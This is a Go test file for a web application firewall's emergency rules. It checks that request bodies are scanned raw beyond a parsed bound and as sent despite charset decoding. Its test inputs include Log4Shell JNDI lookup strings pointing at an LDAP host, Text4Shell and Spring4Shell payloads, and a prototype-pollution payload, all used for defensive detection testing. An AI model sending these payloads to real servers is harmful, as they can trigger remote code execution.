package edgewaf

import (
	"encoding/json"
	"fmt"
	"net/url"
	"strings"
	"testing"

	"github.com/onebox-faas/faas/pkg/api"
	"github.com/onebox-faas/faas/pkg/gateway"
)

// libraryInspector is an Inspector running the starter library with every
// rule in block, as an operator would run it.
func libraryInspector(t *testing.T) *Inspector {
	t.Helper()
	set := loadEmergencyLibrary(t)
	for k := range set.Rules {
		set.Rules[k].Mode = api.EdgeWAFEmergencyModeBlock
	}
	raw, err := json.Marshal(set)
	if err != nil {
		t.Fatal(err)
	}
	rules := NewEmergencyRules(nil)
	if err := rules.Set(raw); err != nil {
		t.Fatal(err)
	}
	i, _ := newClockedInspector(&recordingObserver{})
	return i.WithEmergencyRules(rules)
}

// jsonFields is a JSON object of n benign string fields, then extra.
func jsonFields(n int, extra string) string {
	var b strings.Builder
	b.WriteString("{")
	for k := range n {
		fmt.Fprintf(&b, `"f%d":"value %d",`, k, k)
	}
	b.WriteString(extra + "}")
	return b.String()
}

// formFields is a form of n benign pairs, then extra.
func formFields(n int, extra string) string {
	var parts []string
	for k := range n {
		parts = append(parts, fmt.Sprintf("f%d=value+%d", k, k))
	}
	return strings.Join(append(parts, extra), "&")
}

// adr: 20261202210153 amendment 7 — a payload past the parsed check's bound
// (the first EdgeWAFMaxInlineBodyBytes, EdgeWAFMaxInlineBodyFields fields)
// is still found: the phase-2 rules scan the body raw up to
// EdgeWAFEmergencyMaxBodyBytes. Past that it is not read.
func TestCheckEmergencyRawPass(t *testing.T) {
	padding := strings.Repeat("a", 10<<10)
	rsc := `{"then":"$1:__proto__:then","get":"$1:constructor:constructor"}`
	for _, tc := range []struct {
		name string
		s    gateway.WAFSample
		want string // "" for no match
	}{
		{"log4shell in the 20th json field", jsonSample("/api", jsonFields(19, `"x":"${jndi:ldap://x/a}"`)), "GM-0001"},
		{"log4shell after 10 KiB of padding", jsonSample("/api", `{"pad":"`+padding+`","x":"${jndi:ldap://x/a}"}`), "GM-0001"},
		{"log4shell json escape far in", jsonSample("/api", jsonFields(30, `"x":"${jndi:ldap://x/a}"`)), "GM-0001"},
		{"text4shell in a late form field", emergencySample(nil, "/render", formFields(40, "tpl="+url.QueryEscape("${script:javascript:1}"))), "GM-0003"},
		{"spring4shell after many form fields", emergencySample(nil, "/greeting", formFields(40, "class.module.classLoader.resources.context.parent.pipeline.first.pattern=x")), "GM-0002"},
		{"spring4shell json key far in", jsonSample("/greeting", jsonFields(30, `"class.module.classLoader.URLs[0]":"0"`)), "GM-0002"},
		{"react2shell after padding", typedSample("/", "text/plain;charset=UTF-8", `["`+padding+`",`+rsc+`]`), "GM-0005"},
		{"benign large json", jsonSample("/api", jsonFields(2000, `"note":"costs $5: constructor kit, ${HOME} and ${PORT:-80}"`)), ""},
		{"benign large form", emergencySample(nil, "/c", formFields(500, "comment="+url.QueryEscape("see class.module notes"))), ""},
		{"past the read bound", jsonSample("/api", `{"pad":"`+strings.Repeat("a", api.EdgeWAFEmergencyMaxBodyBytes)+`","x":"${jndi:ldap://x/a}"}`), ""},
	} {
		t.Run(tc.name, func(t *testing.T) {
			res := libraryInspector(t).CheckEmergency(tc.s, nil)
			var got []string
			for _, m := range res.Matches {
				got = append(got, m.ID)
			}
			switch {
			case tc.want == "" && len(got) > 0:
				t.Fatalf("matched %v (%s), want none", got, res.Outcome)
			case tc.want != "" && (len(got) != 1 || got[0] != tc.want):
				t.Fatalf("matched %v (%s), want [%s]", got, res.Outcome, tc.want)
			}
		})
	}
}

// adr: 20261202210153 amendment 7 — the raw pass scores only the body: a
// header payload is matched once, by the parsed check, and a body within
// the parsed bound gets no raw pass.
func TestCheckEmergencyRawPassOnlyPastBound(t *testing.T) {
	i := libraryInspector(t)
	s := jsonSample("/api", jsonFields(30, `"x":"ok"`))
	s.Header.Set("User-Agent", "${jndi:ldap://x/a}")
	res := i.CheckEmergency(s, nil)
	if len(res.Matches) != 1 || res.Matches[0].ID != "GM-0001" {
		t.Fatalf("matches %+v, want GM-0001 once", res.Matches)
	}
	e := i.emergency.load()
	if found, err := e.CheckRawBody(s, []byte(`{"x":"fine"}`), nil, nil); err != nil || len(found) != 0 {
		t.Fatalf("raw pass over a benign body = %v, %v", found, err)
	}
	// Excluded rules stay excluded in the raw pass.
	far := jsonSample("/api", jsonFields(30, `"x":"${jndi:ldap://x/a}"`))
	if res := i.CheckEmergency(far, []string{"GM-0001"}); len(res.Matches) != 0 {
		t.Fatalf("excluded GM-0001 matched in the raw pass: %+v", res.Matches)
	}
}

// BenchmarkCheckEmergencyRawPass is the raw pass's cost over a benign body
// past the parsed bound, by body size and rule count (amendment 7).
func BenchmarkCheckEmergencyRawPass(b *testing.B) {
	for _, n := range []int{5, 50} {
		e, err := CompileEmergency(emergencyLoadSet(b, n))
		if err != nil {
			b.Fatal(err)
		}
		for _, kib := range []int{4, 16, 64} {
			body := []byte(jsonFields(kib*1024/16, `"note":"ok"`))[:kib*1024]
			s := jsonSample("/api", string(body))
			b.Run(fmt.Sprintf("rules=%d/body=%dKiB", n, kib), func(b *testing.B) {
				b.ReportAllocs()
				for b.Loop() {
					if _, err := e.CheckRawBody(s, body, nil, nil); err != nil {
						b.Fatal(err)
					}
				}
			})
		}
	}
}

// adr: 20261202210153 amendment 9 — a body the gateway decoded is also
// scanned as sent: an app that ignores the declared charset or coding
// parses those bytes, so decoding alone would hide an ASCII exploit sent
// with charset=utf-16le.
func TestCheckEmergencyScoresSentBody(t *testing.T) {
	i := libraryInspector(t)
	s := jsonSample("/api", "{\"x\":\"\u6b7b\u5b57\"}") // what the decoding read
	s.SentBody = []byte(`{"x":"${jndi:ldap://x/a}"}`)
	res := i.CheckEmergency(s, nil)
	if len(res.Matches) != 1 || res.Matches[0].ID != "GM-0001" {
		t.Fatalf("matches %+v, want GM-0001 from the body as sent", res.Matches)
	}
	s.SentBody = []byte(`{"x":"fine"}`)
	if res := i.CheckEmergency(s, nil); len(res.Matches) != 0 {
		t.Fatalf("benign body as sent matched %+v", res.Matches)
	}
}
